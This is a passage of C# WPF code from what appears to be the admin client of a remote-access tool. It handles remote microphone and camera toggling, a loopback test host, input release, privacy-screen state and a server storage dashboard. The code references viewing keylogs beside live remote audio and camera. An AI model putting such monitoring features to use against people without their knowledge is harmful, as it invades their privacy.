        _ = RunUiActionAsync(ToggleRemoteMicrophoneAsync, "ToggleMicrophoneButton_Click");

    private async Task ToggleRemoteMicrophoneAsync()
    {
        ToggleMicrophoneButton.IsEnabled = false;
        try
        {
            await _sessionClient.SetRemoteMicrophoneEnabledAsync(!_sessionClient.RemoteMicrophoneEnabled);
            UpdateMicrophoneButton(_sessionClient.RemoteMicrophoneEnabled);
            SetActivityStatus(_sessionClient.RemoteMicrophoneEnabled
                ? "Your microphone is live on the Host."
                : "Your microphone is muted.");
        }
        catch (Exception ex)
        {
            UpdateMicrophoneButton(false);
            SetActivityStatus($"Microphone unavailable: {UserFriendlyErrorMapper.ToFriendlyMessage(ex)}");
        }
        finally
        {
            ToggleMicrophoneButton.IsEnabled = _activeSessionId is not null
                && _sessionClient.ActiveSessionPermissions.HasFlag(DevicePermission.AudioAccess);
        }
    }

    private void UpdateCameraButtonState()
    {
        if (ToggleCameraButton is null)
            return;

        var open = _activeCameraWindow is not null;
        ToggleCameraButton.Style = (Style)FindResource(open ? "PrimaryButtonStyle" : "SecondaryButtonStyle");
        ToggleCameraButton.ToolTip = open
            ? "Camera window open - click to bring it forward"
            : "Camera";
    }

    private void ToggleCameraButton_Click(object sender, RoutedEventArgs e) =>
        _ = RunUiActionAsync(ToggleRemoteCameraAsync, "ToggleCameraButton_Click");

    private async Task ToggleRemoteCameraAsync()
    {
        if (_activeRemoteHost is not DeviceDto host)
        {
            SetActivityStatus("Select and connect to a Host first.");
            return;
        }

        await OpenCameraWindowAsync(host);
    }

    private Rect? LoadSavedCameraFloatingBounds()
    {
        try
        {
            var config = _configStore.Load();
            if (config.CameraFloatingLeft is double left
                && config.CameraFloatingTop is double top
                && config.CameraFloatingWidth is double width
                && config.CameraFloatingHeight is double height
                && width >= 300
                && height >= 220)
            {
                return new Rect(left, top, width, height);
            }
        }
        catch
        {
            // A damaged config must never prevent the camera from opening.
        }
        return null;
    }

    private void PersistCameraFloatingBounds(Rect bounds)
    {
        try
        {
            var config = _configStore.Load();
            config.CameraFloatingLeft = bounds.Left;
            config.CameraFloatingTop = bounds.Top;
            config.CameraFloatingWidth = bounds.Width;
            config.CameraFloatingHeight = bounds.Height;
            _configStore.Save(config);
        }
        catch
        {
            // Bounds are cosmetic; never crash an active camera session.
        }
    }

    private async Task OpenCameraWindowAsync(DeviceDto host)
    {
        if (_activeCameraWindow is { IsVisible: true } existing)
        {
            if (existing.WindowState == WindowState.Minimized)
                existing.WindowState = WindowState.Normal;
            existing.Activate();
            UpdateCameraButtonState();
            return;
        }

        if (_openingCameraWindow)
            return;

        _openingCameraWindow = true;
        ToggleCameraButton.IsEnabled = false;
        try
        {
            var pendingCleanup = _activeCameraCleanupTask;
            if (pendingCleanup is { IsCompleted: false })
            {
                SetActivityStatus("Waiting for previous camera session to finish releasing hardware…");
                try { await pendingCleanup.WaitAsync(TimeSpan.FromSeconds(10)); } catch { }
            }

            if (_isClosing || _activeSessionId is null)
                return;

            var camera = new CameraWindow(
                _adminVm,
                host,
                enableLiveAudio: true,
                gallery: _galleryService,
                savedFloatingBounds: LoadSavedCameraFloatingBounds(),
                persistFloatingBounds: PersistCameraFloatingBounds);
            camera.SetMainWindow(this);
            camera.Owner = null;
            camera.Topmost = true;
            camera.GalleryRequested += galleryHost =>
            {
                camera.MinimizeToFloating();
                NavigateToSection(AdminNavSection.Gallery);
                ShowFilesSection(showKeylogs: false, preferredHost: galleryHost);
            };
            _activeCameraWindow = camera;
            camera.Closed += (_, _) =>
            {
                if (ReferenceEquals(_activeCameraWindow, camera))
                {
                    _activeCameraWindow = null;
                    _activeCameraCleanupTask = camera.CloseCleanupTask;
                    UpdateCameraButtonState();
                    if (WindowState == WindowState.Minimized)
                        ApplyMinimizedShortcutScope();
                }
            };
            camera.Show();
            UpdateCameraButtonState();
            if (WindowState == WindowState.Minimized)
                ApplyMinimizedShortcutScope();
        }
        finally
        {
            _openingCameraWindow = false;
            if (!_isClosing)
                UpdateSessionControlButtons(_activeSessionId is not null, _sessionClient.ActiveSessionPermissions);
        }
    }

    private async Task ConnectTestRemoteControlFromSelectorAsync(bool askBeforeDownload)
    {
        if (askBeforeDownload
            && !_testHostManager.IsPrepared
            && !_testHostManager.IsAgentRunning)
        {
            ShowTopNotification(
                "Local PC needs the Host agent on this PC (about 70 MB, downloaded once). Download it now?",
                TopNotificationKind.Info,
                primaryLabel: "Download",
                primaryAction: () => _ = StartTestRemoteControlAsync(),
                autoDismiss: false);
            return;
        }

        await StartTestRemoteControlAsync();
    }

    private async Task StartTestRemoteControlAsync()
    {
        if (_activeSessionId is not null)
        {
            ShowTopNotification("Disconnect the active Host before starting Local PC.", TopNotificationKind.Error);
            return;
        }

        _testRemoteControlSetupActive = true;
        RemoteScreenConnectButton.IsEnabled = false;
        SettingsTestComputerConnectButton.IsEnabled = false;
        ShowTopNotification(
            _testHostManager.IsPrepared || _testHostManager.IsAgentRunning
                ? "Starting the Local PC Host..."
                : "Downloading the Host agent for Local PC...",
            TopNotificationKind.Info,
            autoDismiss: false);
        try
        {
            var device = await _testHostManager.EnsureReadyAsync();
            SettingsTestComputerNameText.Text = _testHostManager.TestComputerName;
            if (device is null)
            {
                ShowTopNotification("The test computer is not available. Try again.", TopNotificationKind.Error);
                return;
            }

            await _adminVm.RefreshDevicesOnlyAsync();
            SynchronizeRemoteHostChoices();
            if (!await StartRemoteSessionAsync(device, navigateToRemoteScreen: true))
            {
                ShowTopNotification("The test host did not confirm a live screen connection.", TopNotificationKind.Error);
                return;
            }

            ShowTopNotification("Connected to Local PC on this PC.", TopNotificationKind.Success);
        }
        catch (Exception ex)
        {
            ShowTopNotification(
                $"Local PC failed: {UserFriendlyErrorMapper.ToFriendlyMessage(ex)}",
                TopNotificationKind.Error);
        }
        finally
        {
            _testRemoteControlSetupActive = false;
            SettingsTestComputerConnectButton.IsEnabled = true;
            UpdateRemoteScreenConnectButton();
            UpdateTestComputerButtonsUi();
        }
    }

    private void SettingsTestComputerConnectButton_Click(object sender, RoutedEventArgs e)
        => _ = RunUiActionAsync(() => SettingsTestComputerConnectButton_ClickCoreAsync(sender, e), "SettingsTestComputerConnectButton_Click");

    private async Task SettingsTestComputerConnectButton_ClickCoreAsync(object sender, RoutedEventArgs e)
    {
        SettingsTestComputerConnectButton.IsEnabled = false;
        SettingsTestComputerStatusText.Text = "Preparing the test computer. First use downloads the current Host agent once…";
        try
        {
            var device = await _testHostManager.EnsureReadyAsync();
            if (device is null)
            {
                SettingsTestComputerStatusText.Text = "The test computer is not available. Check the status and try again.";
                return;
            }

            SettingsTestComputerNameText.Text = _testHostManager.TestComputerName;
            SettingsTestComputerStatusText.Text = $"Test host ready: {device.DisplayName}. Opening the normal Remote Screen…";
            await _adminVm.RefreshDevicesOnlyAsync();
            if (!await StartRemoteSessionAsync(device, navigateToRemoteScreen: true))
                SettingsTestComputerStatusText.Text = "The test host did not confirm a live screen connection. Check Diagnostics and try again.";
            else
                SettingsTestComputerStatusText.Text = $"Connected to test host: {device.DisplayName}. Use Disconnect or Stop Test when finished.";
        }
        catch (Exception ex)
        {
            SettingsTestComputerStatusText.Text = $"Test computer failed: {UserFriendlyErrorMapper.ToFriendlyMessage(ex)}";
        }
        finally
        {
            SettingsTestComputerConnectButton.IsEnabled = true;
            UpdateTestComputerButtonsUi();
        }
    }

    private void SettingsTestComputerStopButton_Click(object sender, RoutedEventArgs e)
        => _ = RunUiActionAsync(() => SettingsTestComputerStopButton_ClickCoreAsync(sender, e), "SettingsTestComputerStopButton_Click");

    private async Task SettingsTestComputerStopButton_ClickCoreAsync(object sender, RoutedEventArgs e)
    {
        SettingsTestComputerStopButton.IsEnabled = false;
        SettingsTestComputerConnectButton.IsEnabled = false;
        SettingsTestComputerStatusText.Text = "Stopping the test computer and releasing captured input & resources…";
        try
        {
            EmergencyReleaseSignal.Trigger();
            _shortcutMonitor?.SetExclusiveMode(false);
            if (_activeSessionId is Guid sid && _loopbackSession)
            {
                await StopRemoteControlAsync(sendReleaseAll: true, "Local PC stopped", releasePrivacy: true);
                _shortcutMonitor?.SetEnabled(false);
                _activeSessionId = null;
                _adminVm.ActiveRemoteScreenDeviceId = null;
                _loopbackSession = false;
                _loopbackAudioPlaybackMuted = false;
            _loopbackAudioUserOverride = false;
                _hasRenderedWebRtcFrame = false;
                _lastInputDiag = null;
                _lastCaptureDiag = null;
                _videoRenderer.ClearSession();
                _lastHostCursor = null;
                HideRemoteCursor();
                _privacyScreenEnabled = false;
                _controlMode = _preferredControlMode;
                SetControlModeSelection(_controlMode);
                SetPrivacySelection(false);
                UpdateSessionControlButtons(isConnected: false, DevicePermission.None);
                try { await _sessionClient.TerminateSessionAsync(sid); } catch { }
                UpdateFriendlyConnectionBanner(ConnectionStatusTranslator.FromPhase(FriendlyConnectionState.Idle));
                ResetDiagnosticsHud("Test stopped");
            }

            await _testHostManager.StopAsync();
            SettingsTestComputerStatusText.Text = await _testHostManager.GetStatusAsync();
            SetActivityStatus("Local PC stopped. Captured input and Host resources were released.");
        }
        catch (Exception ex)
        {
            SettingsTestComputerStatusText.Text = $"Could not cleanly stop test host: {UserFriendlyErrorMapper.ToFriendlyMessage(ex)}";
        }
        finally
        {
            SettingsTestComputerConnectButton.IsEnabled = true;
            UpdateTestComputerButtonsUi();
        }
    }

    private void UpdateTestComputerButtonsUi()
    {
        if (SettingsTestComputerStopButton is null)
            return;

        var active = _testHostManager.IsAgentRunning || (_activeSessionId is not null && _loopbackSession);
        SettingsTestComputerStopButton.Visibility = active ? Visibility.Visible : Visibility.Collapsed;
        SettingsTestComputerStopButton.IsEnabled = active;
    }

    private async Task RefreshTestComputerStatusAsync()
    {
        SettingsTestComputerNameText.Text = _testHostManager.TestComputerName;
        SettingsTestComputerStatusText.Text = await _testHostManager.GetStatusAsync();
        UpdateTestComputerButtonsUi();
    }

    private bool _storageDashboardLoading;
    private ServerStorageDashboardDto? _lastStorageDashboard;

    private sealed record StorageCategoryRow(
        string Label,
        long SizeBytes,
        double PercentOfUsed,
        string SizeDisplay,
        string Description,
        Brush BarBrush);

    private sealed record StorageHistoryRow(
        DateTimeOffset CapturedAtUtc,
        double UsedPercent,
        string CapturedDisplay,
        string UsedDisplay);

    private string BuildStorageCleanupSummary()
    {
        if (_lastStorageDashboard is null)
            return "Previous versions and old backups will be cleaned.";

        string Size(string key) => FormatStorageBytes(
            _lastStorageDashboard.Categories.FirstOrDefault(c => c.Key == key)?.SizeBytes ?? 0);
        return $"Previous versions: {Size("previous")} ? Backups: {Size("backup")}";
    }

    private void ClearServerStorageButton_Click(object sender, RoutedEventArgs e)
        => _ = RunUiActionAsync(() => ClearServerStorageButton_ClickCoreAsync(sender, e), "ClearServerStorageButton_Click");

    private async Task ClearServerStorageButton_ClickCoreAsync(object sender, RoutedEventArgs e)
    {
        using var lease = _storageCleanupGuard.TryEnter();
        if (lease is null)
            return;

        if (!_adminVm.IsAdmin || !_sessionClient.SignedInIsPrimaryAdministrator)
            return;

        if (!_confirmationService.Confirm(
                "Clear Server Storage",
                "Delete only verified inactive previous versions, obsolete agent archives, and old backups?\n\n" +
                BuildStorageCleanupSummary() + "\n\n" +
                (StorageIncludeSystemCachesCheck.IsChecked == true
                    ? "Linux OS caches (journald, apt/package caches and disabled snap revisions) will also be cleaned.\n\n"
                    : string.Empty) +
                "The live application, live database, configuration, current release packages, newest database backup, and agent archives used by active invitations are preserved.",
                isDestructive: true))
        {
            return;
        }

        ClearServerStorageButton.IsEnabled = false;
        StorageDashboardStatusText.Visibility = Visibility.Visible;
        StorageDashboardStatusText.Foreground = (Brush)FindResource("MutedTextBrush");
        StorageDashboardStatusText.Text = "Clearing server storage...";
        try
        {
            var result = await _sessionClient.ClearServerStorageAsync(
                new ServerStorageCleanupRequestDto(
                    IncludeTemporaryFiles: true,
                    IncludeOldPackages: true,
                    IncludePreviousBackups: true,
                    IncludeSystemCaches: StorageIncludeSystemCachesCheck.IsChecked == true));
            if (result is null)
            {
                StorageDashboardStatusText.Foreground = (Brush)FindResource("DangerBrush");
                StorageDashboardStatusText.Text = "Clear Storage failed. Only the Primary Administrator can run it.";
                return;
            }

            SetActivityStatus(
                $"Server storage cleared: {FormatStorageBytes(result.RemovedBytes)} recovered " +
                $"({result.RemovedFiles} file(s), {result.RemovedDirectories} folder(s)). " +
                string.Join(" ", result.Details));
            await RefreshStorageDashboardAsync(forceRefresh: true);
        }
        catch (Exception ex)
        {
            StorageDashboardStatusText.Foreground = (Brush)FindResource("DangerBrush");
            StorageDashboardStatusText.Text = UserFriendlyErrorMapper.ToFriendlyMessage(ex);
        }
        finally
        {
            ClearServerStorageButton.IsEnabled = true;
        }
    }

    private async Task RefreshStorageDashboardAsync(bool forceRefresh)
    {
        if (StorageDashboardCard is null || _storageDashboardLoading)
            return;

        if (!_adminVm.IsAdmin || !_sessionClient.SignedInIsPrimaryAdministrator)
        {
            StorageDashboardCard.Visibility = Visibility.Collapsed;
            HeaderStorageWarningBorder.Visibility = Visibility.Collapsed;
            return;
        }
        StorageDashboardCard.Visibility = Visibility.Visible;

        if (!_sessionClient.IsSignedIn)
        {
            StorageDashboardContent.Visibility = Visibility.Collapsed;
            StorageDashboardStatusText.Visibility = Visibility.Visible;
            StorageDashboardStatusText.Foreground = (Brush)FindResource("MutedTextBrush");
            StorageDashboardStatusText.Text = "Sign in to load server storage.";
            return;
        }

        _storageDashboardLoading = true;
        StorageDashboardStatusText.Visibility = Visibility.Visible;
        StorageDashboardStatusText.Foreground = (Brush)FindResource("MutedTextBrush");
        StorageDashboardStatusText.Text = forceRefresh
            ? "Refreshing server storage categories..."
            : "Loading server storage...";

        try
        {
            var dashboard = await _sessionClient.GetServerStorageDashboardAsync(forceRefresh);
            if (dashboard is null)
            {
                StorageDashboardContent.Visibility = Visibility.Collapsed;
                UpdateHeaderStorageWarning(null);
                StorageDashboardStatusText.Foreground = (Brush)FindResource("DangerBrush");
                StorageDashboardStatusText.Text =
                    "Server storage is unavailable. The connected server may not expose the storage dashboard endpoint yet.";
                return;
            }

            ApplyStorageDashboard(dashboard);
        }
        catch (Exception ex)
        {
            StorageDashboardContent.Visibility = Visibility.Collapsed;
            UpdateHeaderStorageWarning(null);
            StorageDashboardStatusText.Foreground = (Brush)FindResource("DangerBrush");
            StorageDashboardStatusText.Text = UserFriendlyErrorMapper.ToFriendlyMessage(ex);
        }
        finally
        {
            _storageDashboardLoading = false;
        }
    }

    private void ApplyStorageDashboard(ServerStorageDashboardDto dashboard)
    {
        _lastStorageDashboard = dashboard;
        var usedPercent = Math.Clamp(dashboard.UsedPercent, 0.0, 100.0);
        StorageDashboardContent.Visibility = Visibility.Visible;
        StorageSystemCacheCleanupPanel.Visibility = dashboard.SystemCacheCleanupAvailable
            ? Visibility.Visible
            : Visibility.Collapsed;
        if (!dashboard.SystemCacheCleanupAvailable)
            StorageIncludeSystemCachesCheck.IsChecked = false;
        StorageSystemCacheScopeText.Text = dashboard.SystemCacheCleanupDescription
            ?? "Linux OS cache cleanup is unavailable on this server.";
        StorageDashboardStatusText.Visibility = Visibility.Collapsed;

        StorageUsedValueText.Text = FormatStorageBytes(dashboard.UsedBytes);
        StorageFreeValueText.Text = FormatStorageBytes(dashboard.AvailableBytes);
        StorageTotalValueText.Text = FormatStorageBytes(dashboard.TotalBytes);
        StorageUsedProgressBar.Value = usedPercent;
        StorageUsedPercentText.Text = $"{usedPercent:F1}%";
        StorageCapturedAtText.Text =
            $"Sampled {DisplayTime.Format(dashboard.CapturedAtUtc)} · {dashboard.VolumeRoot}";

        var warningUsed = dashboard.WarningUsedPercent > 0 ? dashboard.WarningUsedPercent : 50;
        var criticalUsed = dashboard.CriticalUsedPercent > warningUsed ? dashboard.CriticalUsedPercent : 90;
        var highUsed = warningUsed + Math.Max(1, (criticalUsed - warningUsed) / 2);
        var (alertText, alertBrush) = usedPercent switch
        {
            _ when usedPercent >= criticalUsed => ($"Critical: {usedPercent:F1}% used; {FormatStorageBytes(dashboard.AvailableBytes)} free. Free space is required now.", "DangerBrush"),
            _ when usedPercent >= highUsed => ($"High: {usedPercent:F1}% used; {FormatStorageBytes(dashboard.AvailableBytes)} free. Plan cleanup before deploying.", "WarningTextBrush"),
            _ when usedPercent >= warningUsed => ($"Warning: {usedPercent:F1}% used; {FormatStorageBytes(dashboard.AvailableBytes)} free. Review previous versions and backups.", "WarningTextBrush"),
            _ => ($"Healthy: {usedPercent:F1}% used; {FormatStorageBytes(dashboard.AvailableBytes)} free.", "SuccessBrush")
        };
        StorageAlertText.Text = alertText;
        StorageAlertText.Foreground = (Brush)FindResource(alertBrush);
        StorageUsedProgressBar.Foreground = (Brush)FindResource(alertBrush);
        UpdateHeaderStorageWarning(dashboard);

        RenderStoragePie(usedPercent, dashboard.UsedBytes, dashboard.AvailableBytes, dashboard.TotalBytes);

        StorageCategoriesList.ItemsSource = dashboard.Categories
            .Where(c => c.Key != "temporary")
            .Select(c => new StorageCategoryRow(
                c.Label,
                c.SizeBytes,
                Math.Clamp(c.PercentOfUsed, 0.0, 100.0),
                $"{FormatStorageBytes(c.SizeBytes)} ({c.PercentOfUsed:F1}% of used)",
                c.Description,
                (Brush)FindResource(c.Key switch
                {
                    "database" => "AccentBrush",
                    "application" => "PrimaryBrush",
                    "backup" => "SuccessBrush",
                    "previous" => "WarningTextBrush",
                    "system" => "MutedTextBrush",
                    _ => "PrimaryBrush"
                })))
            .ToList();

        StorageHistoryList.ItemsSource = dashboard.History
            .OrderByDescending(p => p.CapturedAtUtc)
            .Take(60)
            .Select(p => new StorageHistoryRow(
                p.CapturedAtUtc,
                Math.Clamp(p.UsedPercent, 0.0, 100.0),
                DisplayTime.Format(p.CapturedAtUtc),
                $"{p.UsedPercent:F1}% · {FormatStorageBytes(p.UsedBytes)} used"))
            .ToList();
    }

    private void RenderStoragePie(double usedPercent, long usedBytes, long freeBytes, long totalBytes)
    {
        if (StoragePieCanvas is null)
            return;
        StoragePieCanvas.Children.Clear();
        const double cx = 75, cy = 58, rx = 64, ry = 44;
        var depth = 10.0;
        var usedAngle = Math.Clamp(usedPercent, 0.0, 100.0) * 3.6;
        var freePercent = Math.Clamp(100.0 - usedPercent, 0.0, 100.0);
        var usedTooltip = $"Used storage\n{FormatStorageBytes(usedBytes)} of {FormatStorageBytes(totalBytes)} ({usedPercent:F1}%)";
        var freeTooltip = $"Free storage\n{FormatStorageBytes(freeBytes)} of {FormatStorageBytes(totalBytes)} ({freePercent:F1}%)";

        // 3D side/shadow, then the free-space top surface.
        var shadow = new System.Windows.Shapes.Ellipse
        {
            Width = rx * 2,
            Height = ry * 2,
            Fill = UiBrushes.FromRgb(0x0B, 0x5A, 0x2E),
            Opacity = 0.75,
            IsHitTestVisible = false
        };
        StoragePieCanvas.Children.Add(shadow);
        Canvas.SetLeft(shadow, cx - rx);
        Canvas.SetTop(shadow, cy - ry + depth);

        if (usedPercent >= 99.9)
        {
            var full = new System.Windows.Shapes.Ellipse
            {
                Width = rx * 2,
                Height = ry * 2,
                Fill = UiBrushes.FromRgb(0xDC, 0x26, 0x26),
                Stroke = Brushes.White,
                StrokeThickness = 1.8
            };
            StoragePieCanvas.Children.Add(full);
            Canvas.SetLeft(full, cx - rx);
            Canvas.SetTop(full, cy - ry);
            AttachStorageSliceHover(full, Math.PI / 2.0, 5.0, usedTooltip);
        }
        else if (usedPercent <= 0.1)
        {
            var full = new System.Windows.Shapes.Ellipse
            {
                Width = rx * 2,
                Height = ry * 2,
                Fill = UiBrushes.FromRgb(0x16, 0xA3, 0x4A)
            };
            StoragePieCanvas.Children.Add(full);
            Canvas.SetLeft(full, cx - rx);
            Canvas.SetTop(full, cy - ry);
            AttachStorageSliceHover(full, Math.PI / 2.0, 5.0, freeTooltip);
        }
        else
        {
            var freeStart = -90.0 + usedAngle;
            var freeSlice = new System.Windows.Shapes.Path
            {
                Data = CreatePieSliceGeometry(freeStart, 360.0 - usedAngle),
                Fill = UiBrushes.FromRgb(0x16, 0xA3, 0x4A),
                Stroke = Brushes.White,
                StrokeThickness = 1.8,
                StrokeLineJoin = PenLineJoin.Round
            };
            StoragePieCanvas.Children.Add(freeSlice);
            AttachStorageSliceHover(
                freeSlice,
                (freeStart + (360.0 - usedAngle) / 2.0) * Math.PI / 180.0,
                5.0,
                freeTooltip);

            var usedSlice = new System.Windows.Shapes.Path
            {
                Data = CreatePieSliceGeometry(-90.0, usedAngle),
                Fill = UiBrushes.FromRgb(0xDC, 0x26, 0x26),
                Stroke = Brushes.White,
                StrokeThickness = 1.8,
                StrokeLineJoin = PenLineJoin.Round
            };
            StoragePieCanvas.Children.Add(usedSlice);
            AttachStorageSliceHover(
                usedSlice,
                (-90.0 + usedAngle / 2.0) * Math.PI / 180.0,
                5.0,
                usedTooltip);
        }

        var usedMid = (-90.0 + usedAngle / 2.0) * Math.PI / 180.0;
        var freeMid = (-90.0 + usedAngle + (360.0 - usedAngle) / 2.0) * Math.PI / 180.0;
        AddPiePercentLabel($"{usedPercent:F0}%", usedMid, usedPercent < 8 ? 0.38 : 0.56);
        AddPiePercentLabel($"{freePercent:F0}%", freeMid, freePercent < 8 ? 0.38 : 0.56);
    }

    private static Geometry CreatePieSliceGeometry(double startDegrees, double sweepDegrees)
    {
        const double cx = 75, cy = 58, rx = 64, ry = 44;
        var geometry = new PathGeometry();
        var figure = new PathFigure { StartPoint = new Point(cx, cy), IsClosed = true };
        var startRadians = startDegrees * Math.PI / 180.0;
        var endRadians = (startDegrees + sweepDegrees) * Math.PI / 180.0;
        var startPoint = new Point(cx + rx * Math.Cos(startRadians), cy + ry * Math.Sin(startRadians));
        var endPoint = new Point(cx + rx * Math.Cos(endRadians), cy + ry * Math.Sin(endRadians));
        figure.Segments.Add(new LineSegment(startPoint, true));
        figure.Segments.Add(new ArcSegment(
            endPoint,
            new Size(rx, ry),
            0,
            sweepDegrees > 180.0,
            SweepDirection.Clockwise,
            true));
        geometry.Figures.Add(figure);
        geometry.Freeze();
        return geometry;
    }

    private static void AttachStorageSliceHover(
        System.Windows.Shapes.Shape slice,
        double midAngle,
        double offset,
        string tooltip)
    {
        var transform = new TranslateTransform();
        slice.RenderTransform = transform;
        slice.ToolTip = tooltip;
        slice.Cursor = Cursors.Hand;
        slice.Opacity = 0.94;
        slice.MouseEnter += (_, _) => AnimateStorageSlice(
            slice,
            transform,
            Math.Cos(midAngle) * offset,
            Math.Sin(midAngle) * offset,
            1.0);
        slice.MouseLeave += (_, _) => AnimateStorageSlice(slice, transform, 0, 0, 0.94);
    }

    private static void AnimateStorageSlice(
        System.Windows.Shapes.Shape slice,
        TranslateTransform transform,
        double x,
        double y,
        double opacity)
    {
        var easing = new QuadraticEase { EasingMode = EasingMode.EaseOut };
        var duration = TimeSpan.FromMilliseconds(120);
        transform.BeginAnimation(TranslateTransform.XProperty, new DoubleAnimation(x, duration) { EasingFunction = easing });
        transform.BeginAnimation(TranslateTransform.YProperty, new DoubleAnimation(y, duration) { EasingFunction = easing });
        slice.BeginAnimation(UIElement.OpacityProperty, new DoubleAnimation(opacity, duration) { EasingFunction = easing });
    }

    private void AddPiePercentLabel(string text, double midAngle, double radiusScale)
    {
        const double cx = 75, cy = 58, rx = 64, ry = 44;
        var label = new TextBlock
        {
            Text = text,
            FontSize = 15,
            FontWeight = FontWeights.Bold,
            Foreground = Brushes.White,
            TextAlignment = TextAlignment.Center,
            IsHitTestVisible = false
        };
        label.Measure(new Size(double.PositiveInfinity, double.PositiveInfinity));
        var x = cx + rx * radiusScale * Math.Cos(midAngle);
        var y = cy + ry * radiusScale * Math.Sin(midAngle);
        Canvas.SetLeft(label, x - label.DesiredSize.Width / 2.0);
        Canvas.SetTop(label, y - label.DesiredSize.Height / 2.0);
        StoragePieCanvas.Children.Add(label);
    }

    private void UpdateHeaderStorageWarning(ServerStorageDashboardDto? dashboard)
    {
        if (HeaderStorageWarningBorder is null || HeaderStorageWarningText is null)
            return;

        var show = _sessionClient.SignedInIsPrimaryAdministrator
            && dashboard is { Status: "warning" or "critical" };
        HeaderStorageWarningBorder.Visibility = show ? Visibility.Visible : Visibility.Collapsed;
        if (!show || dashboard is null)
            return;

        var used = Math.Clamp(dashboard.UsedPercent, 0.0, 100.0);
        HeaderStorageWarningText.Text =
            dashboard.Status == "critical"
                ? $"Server storage CRITICAL: {used:F1}% used, {FormatStorageBytes(dashboard.AvailableBytes)} free. Clear storage now."
                : $"Server storage warning: {used:F1}% used, {FormatStorageBytes(dashboard.AvailableBytes)} free. Review previous versions and backups.";
        HeaderStorageWarningText.Foreground = (Brush)FindResource(
            dashboard.Status == "critical" ? "DangerBrush" : "WarningTextBrush");
    }

    private static string FormatStorageBytes(long bytes)
    {
        if (bytes <= 0)
            return "0 B";

        string[] units = ["B", "KB", "MB", "GB", "TB", "PB"];
        double value = bytes;
        var unit = 0;
        while (value >= 1024 && unit < units.Length - 1)
        {
            value /= 1024;
            unit++;
        }

        return unit == 0
            ? $"{value:0} {units[unit]}"
            : $"{value:0.0} {units[unit]}";
    }

    private void ToggleAudioButton_Click(object sender, RoutedEventArgs e) =>
        _ = RunUiActionAsync(ToggleRemoteAudioAsync, "ToggleAudioButton_Click");

    private async Task ToggleRemoteAudioAsync()
    {
        if (_activeSessionId is not Guid sid)
            return;

        var perms = _sessionClient.ActiveSessionPermissions;
        if (!perms.HasFlag(DevicePermission.AudioAccess))
        {
            SetActivityStatus("Remote audio unavailable: AudioAccess permission not granted.");
            return;
        }

        var next = !_remoteAudioEnabled;
        if (_loopbackSession)
            _loopbackAudioUserOverride = true;
        _loopbackAudioPlaybackMuted = _loopbackSession && !next;
        try
        {
            await _sessionClient.SetRemoteAudioPlaybackAsync(next);
            _remoteAudioEnabled = _sessionClient.RemoteAudioEnabled;
            UpdateSessionControlButtons(isConnected: true, perms);
            SetActivityStatus(next
                ? (_loopbackSession ? "Host environment audio enabled (loopback test - mute if feedback occurs)." : "Host environment audio enabled.")
                : "Host audio muted.");
        }
        catch (Exception ex)
        {
            SetActivityStatus(UserFriendlyErrorMapper.ToFriendlyMessage(ex));
        }
    }

    private async Task StopRemoteControlAsync(bool sendReleaseAll, string reason, bool silent = false, bool releasePrivacy = false)
    {
        var wasActive = _remoteControlActive;
        var wasExclusive = _controlMode == ControlMode.Exclusive;
        var stopEpoch = Interlocked.Increment(ref _controlStateEpoch);
        _remoteControlActive = false;
        _shortcutMonitor?.SetCaptureRemoteKeys(false);
        if (_loopbackSession && (wasActive || wasExclusive))
            EmergencyReleaseSignal.Trigger();
        if (releasePrivacy)
        {
            _privacyScreenEnabled = false;
            SetPrivacySelection(false);
        }
        Interlocked.Exchange(ref _pendingMoveSeq, 0);
        Interlocked.Exchange(ref _lastMoveSentSeq, 0);
        _moveFlushTimer?.Stop();
        _activePressedMouseButtons.Clear();
        _shortcutMonitor?.SetExclusiveMode(false);
        if (_activeSessionId is null)
            _shortcutMonitor?.SetEnabled(false);
        if (releasePrivacy || !_privacyScreenEnabled)
            StopInputHeartbeat();
        HideControllerCursors();
        UpdateSessionControlButtons(_activeSessionId is not null, _sessionClient.ActiveSessionPermissions);

        await _controlTransitionLock.WaitAsync();
        try
        {
            if (_activeSessionId is not Guid sid)
                return;

            // A newer start or mode switch supersedes this stop. Never publish a stale
            // controlActive=false to the Host or clobber SessionClient._lastControlActive.
            if (Interlocked.Read(ref _controlStateEpoch) != stopEpoch || _remoteControlActive)
                return;

            CancelControlPolicyWait();

            if (wasActive && sendReleaseAll)
            {
                try
                {
                    await _sessionClient.SendRemoteInputAsync(new RemoteInputEventDto(
                        sid,
                        0,
                        RemoteInputEventKind.ReleaseAll,
                        SentAtUtc: DateTimeOffset.UtcNow));
                }
                catch
                {
                    // Best-effort ReleaseAll when leaving the video, losing focus or disconnecting.
                }
            }

            if (wasActive || releasePrivacy)
            {
                try
                {
                    var keepPrivacy = !releasePrivacy && _privacyScreenEnabled;
                    await _sessionClient.ReportRemoteControlStateAsync(
                        sid,
                        controlActive: false,
                        _remoteAudioEnabled,
                        ControlMode.Shared,
                        privacyScreenEnabled: keepPrivacy);
                }
                catch
                {
                    // Ignore best-effort state report errors on teardown.
                }
            }
        }
        finally
        {
            _controlTransitionLock.Release();
        }
    }
    private async Task RefreshActiveHostLockStateAsync()
    {
        if (_activeSessionId is null || _activeRemoteHost is not { } activeHost)
            return;

        try
        {
            var devices = await _sessionClient.GetAuthorisedDevicesAsync();
            var latest = devices.FirstOrDefault(d => d.Id == activeHost.Id);
            if (latest is null)
                return;

            SetHostLockedUi(latest.IsInteractiveSessionLocked);
        }
        catch
        {
            // Best-effort; the next periodic refresh retries.
        }
    }

    private void ApplyActiveHostLockState()
    {
        if (_activeSessionId is null || _activeRemoteHost is not { } activeHost)
            return;

        var latest = _adminVm.AllDevices.FirstOrDefault(d => d.Id == activeHost.Id);
        if (latest is null)
            return;

        SetHostLockedUi(latest.IsInteractiveSessionLocked);
    }

    private void UpdateSessionControlButtons(bool isConnected, DevicePermission perms)
    {
        ApplyActiveHostLockState();
        IceRestartButton.IsEnabled = isConnected;

        var frameReady = isConnected
            && _lastRenderedFrameUtc != DateTime.MinValue
            && DateTime.UtcNow - _lastRenderedFrameUtc < TimeSpan.FromSeconds(10);
        var hasControlPermission = perms.HasFlag(DevicePermission.ControlMouse) || perms.HasFlag(DevicePermission.ControlKeyboard);
        var canControl = frameReady && hasControlPermission;
        var selectedHost = RemoteScreenHostSelector?.SelectedItem as DeviceDto;
        var localTestSelected = selectedHost?.Id == TestRemoteControlOptionId;
        var canChangeMode = !_controlModeChanging
            && (isConnected
                ? perms.HasFlag(DevicePermission.ViewScreen)
                : selectedHost is not null && !localTestSelected);
        var canControlMode = canChangeMode
            && (!isConnected || (hasControlPermission && !_loopbackSession));
